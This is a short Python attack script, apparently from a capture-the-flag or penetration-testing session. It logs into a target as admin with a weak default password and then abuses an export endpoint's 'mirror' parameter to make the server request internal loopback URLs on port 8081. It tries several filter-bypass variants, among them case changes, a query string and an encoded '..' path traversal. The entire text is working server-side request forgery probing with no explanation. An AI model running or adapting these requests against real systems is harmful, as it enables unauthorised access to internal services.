from h import S, txt
import json
s=S(); s.post("/login",{"username":"admin","password":"123456"})
def raw(url):
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":url}),{"Content-Type":"application/json"})
    return txt(bd)
print(raw("http://127.1:8081/health/"))
print(raw("http://127.1:8081/HEALTH"))
print(raw("http://127.1:8081/health?x=1"))
print(raw("http://127.1:8081/favicon.ico"))
print(raw("http://127.1:8081/static/"))
print(raw("http://127.1:8081/%2e%2e/health"))
